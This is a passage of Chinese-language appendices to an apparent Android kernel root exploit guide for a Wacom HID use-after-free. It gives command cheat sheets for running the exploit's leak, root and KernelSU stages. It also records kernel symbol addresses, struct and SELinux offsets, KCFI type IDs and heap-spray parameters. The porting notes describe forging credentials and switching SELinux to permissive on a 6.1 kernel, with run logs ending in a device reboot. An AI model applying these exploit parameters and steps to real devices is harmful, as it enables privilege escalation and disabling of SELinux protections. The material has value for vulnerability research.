| KSU | 官方 v3.3.1 `android12-5.10` LKM；`init_cred=0xffffffc00a7c0a60`；227 行符号表；KO APP `libksud.so` |
| 实测 | 2026-12-12：约 90 s 首次 panic；633 s 重试成功，`su -c id` uid 0，`u:r:ksu:s0`，Enforcing |

其他 `selinux_state` 字段偏移（profile 记录）：`enforcing@0`、
`checkreqprot@1`、`initialized@2`、`policycap@3`、`avc@0x48`、`policy@0x50`；
`selinux_enforcing_off=0`、`selinux_checkreqprot_off=1`、
`selinux_initialized_off=2`、`selinux_policycap_off=3`、
`selinux_avc_off=72`、`selinux_policy_off=80`。这些用于核对，不用于当前写入链。

## 附录 B：常用命令速查

```sh
# 设备信息
adb -s "$SERIAL" shell 'uname -a; id; id -Z; getenforce; getconf PAGE_SIZE'
adb -s "$SERIAL" shell 'ls -l /dev/uhid /sys/kernel/tracing/tracing_on \
  /sys/kernel/tracing/events/kmem/rss_stat/trigger \
  /sys/kernel/tracing/per_cpu/cpu0/trace_pipe_raw'

# 内核镜像/符号
magiskboot unpack boot.img
scripts/extract-vmlinux kernel > vmlinux.raw
vmlinux-to-elf kernel vmlinux.elf
nm -n vmlinux.elf | grep -E 'uhid_device_add_worker|input_handle_event|prepare_creds|avc_alloc_node'
llvm-objdump -d --no-show-raw-insn --disassemble-symbols=input_handle_event vmlinux.elf

# KSU 符号表/打补丁验证
readelf -sW lkm-aarch64-android12-5.10_kernelsu.ko | awk '$7=="UND" && $8!="" {print $8}' | sort -u
readelf -sW /tmp/out.ko | grep -c ' UND '

# 运行（注意：先在稳定 boot、Enforcing、只读阶段检查）
DITING_SERIAL="$SERIAL" sh tool/run.sh check
DITING_SERIAL="$SERIAL" sh tool/run.sh leak
DITING_SERIAL="$SERIAL" sh tool/run.sh root
DITING_SERIAL="$SERIAL" sh tool/run.sh ksu
```

---

## 附录 C：跨内核代际移植经验（以 6.1.157 为例）

以下是一次 6.1.157 内核移植的通用化总结：设备型号、网络地址、构建号、
工作目录均已省略。它移植的目标不是 diting，diting 5.10.246 只在
开头作为“现有 exp 不能直接套用”的基线被分析；完整的操作步骤仍以本文
第 3～7 节为准，这里只总结跨代际差异和容易踩的坑。

### C.1 目标环境特征（6.1.157 示例）

| 项目 | 特征 |
|---|---|
| 设备 | 某 aarch64 Android 16 设备，OEM ROM，A/B slot（活动 `_a`） |
| 内核 | `6.1.157-android14-11` 系列（具体构建号随固件），build 2026-08-07，clang/LLD 17.0.2 |
| SELinux | Enforcing；shell uid 2000 `u:r:shell:s0`，组含 `1004(input)`、`3011(uhid)`、`3012(readtracefs)` |
| 已有 root | KernelSU 模块已加载，`su` 为 `u:r:ksu:s0`；仅用于**只读**拉取 boot 分区/config/BTF/policy |
| 配置要点 | `CONFIG_HID_WACOM=y`、`UHID=y`、`CFI_CLANG=y`（实际为 KCFI 内联检查）、`KALLSYMS_ALL=y`、`DEBUG_INFO_BTF=y`、`KASAN=y`/`KASAN_HW_TAGS=y`、`ARM64_MTE=y`、`KFENCE=y`（500） |
| 实际缓解状态 | `/proc/cpuinfo` 无 `mte` feature，MTE 未暴露，KASAN_HW_TAGS 未激活；`panic_on_warn=0`、`perf_event_paranoid=-1`、`kptr_restrict=2`；`/proc/kallsyms` 连 `su` 也 Permission denied |

### C.2 材料获取（通用方式）

```sh
# 设备已有授权 root，可只读拉取
adb exec-out su -c 'cat /proc/config.gz' > config.gz
adb exec-out "su -c 'cat /dev/block/by-name/boot_a'" > boot_a.img
# 解析 Android boot header（magic=ANDROID!，header version/size、kernel size 字段）
# 得到 kernel 的字节偏移和大小后 dd 出来：
dd if=boot_a.img of=kernel.bin bs=4096 skip=1 count=<kernel_size/4096>
vmlinux-to-elf kernel.bin vmlinux.elf        # 宿主机上约几十秒；会提示地址警告但可用
# BTF / SELinux policy：shell 直接读可能被拒，经授权 su 先写到设备 /data/local/tmp 再拉
adb shell "su -c 'cat /sys/kernel/btf/vmlinux > /data/local/tmp/kernel.btf'"
adb exec-out "su -c 'cat /data/local/tmp/kernel.btf'" > vmlinux.btf
adb shell "su -c 'cat /sys/fs/selinux/policy > /data/local/tmp/kernel.sepolicy'"
adb exec-out "su -c 'cat /data/local/tmp/kernel.sepolicy'" > selinux.policy
```

- 参考重建结果：10 万级符号（示例 103,622）、约 38.9 MB ELF、基址
  `0xffffffc008000000`。
- 宿主机没有 `bpftool`/`pahole` 时，可写一个小 Python 脚本直接解析 BTF 的
  `size`/成员 offset/bitfield（BTF 原始格式解析）。留存反汇编：
  `wacom_wac_event.dis`、`wacom_raw_event.dis`、`input_handle_event.dis`、
  `input_to_handler.dis`、`input_pass_values.dis`、`prepare_creds.dis`。
- 普通无 root 设备：从官方 OTA 的 `payload.bin` 提 boot 镜像、config/BTF 用
  内核镜像/source 提，不要依赖 `su`。

### C.3 静态漏洞结论（6.1.157 示例值，不可跨 build 复用）

- `wacom_wac_event = 0xffffffc0087f38b0`（示例）：`ldr [x8,#0x328]` 取
  `wacom->wacom_wac.shared` → `ldr [x8,#0x10]` 取 `shared->touch_input` →
  `bl input_event` 发 `EV_SW/SW_MUTE_DEVICE` → 再次 reload shared →
  `bl input_event` 发 `EV_SYN`；没有 RCU 锁/lifetime 保护。
- `wacom_remove_shared_data`（示例 `0xffffffc008f2f5c8`）：只清
  `shared->touch`(+0x20)/`shared->pen`(+0x18)，**不清
  `shared->touch_input`**（+0x10），也没有 `synchronize_rcu`；kref release
  做 mutex + list_del + `kfree`。
- `wacom_raw_event`（示例 `0xffffffc008f2e618`）含内联的
  `wacom_wac_pen_serial_enforce`（`wacom_equivalent_usage`、
  `hid_field_extract`、kfifo 辅助调用），所以 CVE-2026-98499 的泄漏面也在。
- 上游修复 `ef32877368a7`（6.12 backport `1178927ffa54`）会加入
  `__rcu touch_input`、`wacom_report_touch_mute()` 的
  `guard(rcu)`/`rcu_dereference`、`wacom_remove_shared_data` 的
  `rcu_assign_pointer(..., NULL)` + `synchronize_rcu()`；目标内核中全都没有。

### C.4 从 BTF/反汇编/符号得到的值（6.1.157 示例）

符号（`nm -n vmlinux.elf`）：

| 项 | 示例值 |
|---|---|
| `sym_uhid_worker` | `0xffffffc008f07360`（`uhid_device_add_worker`） |
| `sym_ihe_default` | `0xffffffc00893bc68`（`input_to_handler`） |
| `sym_inject_event` | `0xffffffc0085a23f8`（`input_inject_event`） |
| `sym_selinux_state` | `0xffffffc00a29d320` |
| `sym_init_cred` | `0xffffffc00a072068` |
| `sym_per_cpu_offset` | `0xffffffc00a04bb20` |
| `sym_runqueues` | `0xffffffc00a0306c0` |
| `sym_input_dev_list` | `0xffffffc00a19e450` |
| 另查得 | `input_handle_event`、`input_event`、`prepare_creds`、`security_prepare_creds`、`init_task` 等按 `nm` 逐个查 |
| `cred_site_low21` | 示例 `0x594fc`（`prepare_creds` 中 `bl kmem_cache_alloc` 的返回地址 `& 0x1fffff`）；`security_prepare_creds` 的 `__kmalloc` 返回 low21 示例 `0x32008`（本链未用） |

结构布局（BTF，值为该 6.1.157 构建示例）：

- `input_dev`：size **1608**（`0x648`，仍 `kmalloc-2k`）；evbit `0x28`、swbit
  `0xc8`、sw `0x1d0`、event `0x1f0`、grab `0x1f8`、event_lock `0x200`、
  h_list `0x5d0`、node `0x5e0`、num_vals `0x5f0`、max_vals `0x5f4`、
  vals `0x5f8`、inhibited `0x620`、absbit `0x98`、absinfo `0x158`。
- `input_handle`：size **80**（`0x50`；diting 5.10 为 72、5.15 为 88）；
  dev `24`、handler `32`；**6.1 没有 `handle_events` 字段**（profile 里的
  `input_handle_events_off=40` 会被忽略）。
- `input_handler`：event `+0x8`、events `+0x10`、filter `+0x18`。
- `task_struct`：real_cred `0x830`、cred `0x838`、comm `0x848`；
  `rq` curr 2720、idle 2728。
- `cred`：size **0xb0**（176），trace `cred_req/bytes=176`（diting 为
  `0xa8`）；uid 4、euid 20、securebits 36、cap_permitted 48、cap_effective 56、
  cap_bset 64、security 120、user 128、user_ns 136、rcu 160（rcu size 16）。
- `selinux_state`：enforcing 0、`initialized@2`、avc `0x48`、policy `0x50`；
  `selinux_restore_value=0x00010000`（65536）；`avc_node` 72 B。
- `uhid_device`：size 9264；`input_buf@0x50`（`input2.data` `+0x56=86`，
  OOB 读 `data+2+4*j`，`serial_read_base_off=88`）、`waitq@0x1170`（head 自指针
  `+0x1178=4472`）、qlock `+0x1188`、head 字节 `+0x118c=4492`、outq
  `+0x1190=4496`、worker `+0x2400=9216`、worker.func `+0x2418=9240`；
  index 仍为 `IDX_WAITQ_LO=1096/1097`、`IDX_WORKER_LO=2288/2289`。
- 其他：`wacom.wacom_wac@+0x10`、`hdev@+0x3d8`；`wacom_wac.shared@0x318`
  （即 `wacom+0x328`）；`wacom_shared` 的 `touch_input+0x10`、`pen+0x18`、
  `touch+0x20`、`has_mute_touch_switch+0x28`、`is_touch_on+0x29`。
- KCFI（反汇编 `input_to_handler` / `input_pass_values`）：示例
  `kcfi_handle_events=0xc9803d90`（`handler->events`）、
  `kcfi_handler_event=0xf756b983`（`handler->event`，即 `input_inject_event`
  入口 -4 处）；另见 filter/dev->event 的 typeid。旧文档/头注释里的 KCFI ID
  可能来自其他内核代际（例如 6.18），不可盲信；实际调用必须由真实函数入口
  的 KCFI typeid 匹配。

### C.5 移植方式与改动（通用步骤）

- 把多机型基线仓库复制到新的 port 目录，基于已有的 profile 驱动 `real_cred`
  模式建立新 profile；删除旧设备的 profile，生成 `<device>-<release>-profile.json`
  （`verified` 初始为 0）。
- 与基线 profile 的差异：上面的符号/偏移/KCFI ID；spray 几何可沿用（pairs 24、
  len 1664、count 4096、spread 300、skb_req 2048；因为 `input_dev` 1608 仍在
  kmalloc-2k）；`c_off_h/p/d/scratch` 3512/640/800/2560 等 serialize 类偏移
  可能不变，但 `c_off_e`/`c_off_fake` 要按新的假 `input_dev` 大小（例如 1608）
  调整，避免重叠/对齐问题。
- 代码差异示例：删除对已不存在的 `handle_events` 字段的写入，只设置
  `P->event = SYM_INJECT_EVENT + slide`；新增 `SEL_INIT_OFF`，恢复检查同时看
  enforcing 与 initialized；同步更新 defuzz 相关注释。
- trace probe 修复：6.1 的 `rss_stat` trigger 只在 `tracing_on=1` 时提交；
  probe 初期可能 `result=empty matches=0`，检查默认 per-CPU buffer（约 7 KB）
  是否被 probe 自身 kmalloc 冲掉；把 probe 的输入大小改成目标 `sizeof(input_dev)`
  （示例 1600→1608）、增加 `trace_buffer_enlarge()/restore()`（临时写
  `buffer_size_kb=1024`，结束恢复原值）、kick 前后控制 `tracing_on`。
  直接写 `events/kmem/kmalloc/enable` 可能被拒，但
  `events/kmem/rss_stat/trigger` 可用；`trace_pipe_raw` 阻塞需 `timeout`。
- KSU：该 `real_cred` 链**不需要内核 KSU 符号表**；把 uid-0/full-cap 进程交给
  管理器自己的 `libksud.so` late-load。先用 `ksud-probe` 实测管理器包名、
  KMI（示例 `android14-6.1`）和 `libksud.so` 路径，从匹配版本的管理器 APK
  取 `lib/arm64-v8a/libksud.so`（示例约 4.8 MB）；不需要 vermagic/precheck
  表（base `real_cred` 本身没有这些 gate）。
- 构建：NDK r29 的 `aarch64-linux-android29-clang -O2 -static -Wall ... -c
  exp.c` 再静态链接 `-ldl`，产物约 2 MB aarch64 ELF；把 `exp` 与
  `profile.json` 推到 `/data/local/tmp/cve99491/`。

### C.6 运行结果（示例，未达成功结论）

1. `./exp ksud-probe`：正常探测到 manager/KMI/libksud。
2. `trace-probe`：按 C.5 修复后成功找到 kmalloc 记录（示例
   `req=1608 alloc=2048 site=...`）。
3. 只做 anchor：`CVE99491_ANCHOR_ONLY=1 ./exp --mode=real_cred` 成功输出
   `worker.func=...`、`slide=...`、`anchor base=... aligned=yes`（经过 slot
   reuse 重试）。
4. 完整链尝试：`./exp --mode=real_cred --no-ksu --force-fire` 到 oracle hit
   （touch 槽被 skb 回收）、self cell、`uinput trigger ...`；随后
   `input_dev_list node invalid 0`、`uinput setup failed; pad chain fallback`；
   仍继续到 `task verified`、`permissive try 1 enforce=0 ufail=0`、
   `oom_score_adj=-1000`、forged cred。
5. 之后设备 `adb offline` 约 20 s 后恢复，network adb 端口变化、`boot_id`
   变化、uptime 归零——**设备重启了**。未取到 dmesg/pstore，无法确定是 panic
   还是 uid-0 后续操作导致；`--no-ksu` 仍走到真实 cred 伪造，不能排除链内
   错误写/回收问题。最后只核查了 `input_dev_list` 自指针方向。
6. **结论**：未达成 setcon/root shell/KSU late-load，profile 仍 `verified: 0`。

### C.7 通用教训

1. 先确认目标不是 diting：diting 5.10.246 的偏移、符号、precheck 都不适用。
2. README 声称的 `scripts/adapt.py` 可能没随仓库提交；要可复现就把 BTF 解析和
   `nm`/`objdump` 推导脚本写进仓库。无 root 的 `adbd` 可能读不到 BTF/
   kallsyms，需用官方 OTA 镜像或已有授权的 root 只读拉取。
3. **6.1 input core 是最大差异**：`input_handle` 88→80 且没有 `handle_events`；
   6.1 路径是 `input_pass_values -> input_to_handler -> handler->event`，P 的
   filter/events 为 0，仅需把 event 设为 `input_inject_event`。不要照搬 6.18
   的 `handle_events` 写入；旧头注释里的 KCFI ID 不要盲信。
4. `selinux_state` 的 `initialized` 偏移与恢复值要按 BTF 核对（示例为 byte 2 /
   `0x00010000`）；恢复判断必须分别看 enforcing 与 initialized，不能只看一个
   字节。
5. 6.1 tracefs：trigger 只在 `tracing_on=1` 生效；默认 7 KB ring 不够，要临时
   扩 `buffer_size_kb` 并恢复；`trace_pipe_raw` 阻塞，必须 `timeout`/有界读；
   `events/*/enable` 不可直接写，但 `rss_stat/trigger` 可写。
6. 尽量使用 profile 驱动（加载时校验 `release == uname -r`），并保留
   `ksud-probe`/`trace-probe`/`--anchor-only` 这类只读阶段；先确认每一层再进
   写链。`real_cred` 链无需 KSU 符号表/vermagic 表，改用管理器自带
   `libksud.so`，管理器版本/路径由 `ksud-probe` 实测。
7. 真机最后在 forged cred 后重启，缺少 panic/pstore 证据；应先解决
   `input_dev_list node invalid 0` / `uinput setup failed; pad chain fallback`，
   记录 `boot_id`、保留完整日志，不要让 `--force-fire` 在未核验时掩盖失败并
   反复触发；network adb 重启后端口会变化。
